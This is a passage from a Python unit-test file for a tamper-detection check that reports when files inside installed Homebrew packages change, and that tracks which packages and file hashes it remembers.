        self.assertEqual(self.found(), [("urgent", "A program inside Homebrew's jq 1.7 changed after it was installed: bin/jq")])
        self.settle()
        os.chmod(target, 0o755)
        self.go()
        self.assertEqual(self.found(), [("urgent", "A program inside Homebrew's pyenv 2.8.0 changed after it was installed: libexec/pyenv")])

    def test_what_is_remembered_shrinks_when_a_package_goes(self):
        self.go()
        memo = json.loads(self.env.db.execute("SELECT v FROM kv WHERE check_id=? AND k='memo'", (CHECK,)).fetchone()[0])
        self.assertIn("/opt/homebrew/Cellar/jq/1.7", memo["kegs"])
        shutil.rmtree(self.real("/opt/homebrew/Cellar/jq"))
        self.go()
        memo = json.loads(self.env.db.execute("SELECT v FROM kv WHERE check_id=? AND k='memo'", (CHECK,)).fetchone()[0])
        self.assertEqual(sorted(memo["kegs"]), ["/opt/homebrew/Cellar/pyenv/2.8.0"])
        self.assertFalse([k for k in memo["files"] if "/jq/" in k])

    def test_what_an_older_version_remembered_is_read_afresh(self):
        self.go()
        self.env.db.execute("UPDATE kv SET v=? WHERE check_id=? AND k='memo'",
                            (json.dumps({"kegs": {"gone": "x"}, "files": {}}), CHECK))
        self.go()
        memo = json.loads(self.env.db.execute("SELECT v FROM kv WHERE check_id=? AND k='memo'", (CHECK,)).fetchone()[0])
        self.assertEqual(memo["v"], mt.MEMO)
        self.assertEqual(sorted(memo["kegs"]), ["/opt/homebrew/Cellar/jq/1.7", "/opt/homebrew/Cellar/pyenv/2.8.0"])
        self.assertEqual(self.found(), [])

    def test_nothing_stored_names_the_real_folders(self):
        self.go()
        self.swap(self.base + "/libexec/pyenv", "one\n")
        self.go()
        self.assertNotIn(self.env.tmp, stored(self.env))

    def test_no_homebrew_at_all_is_a_good_answer(self):
        env = make_env(run=FakeRun())
        engine.run_check(env, registry.CHECKS[CHECK])
        row = env.db.execute("SELECT state FROM checks WHERE check_id=?", (CHECK,)).fetchone()
        self.assertEqual(row["state"], "ok")


if __name__ == "__main__":
    unittest.main()
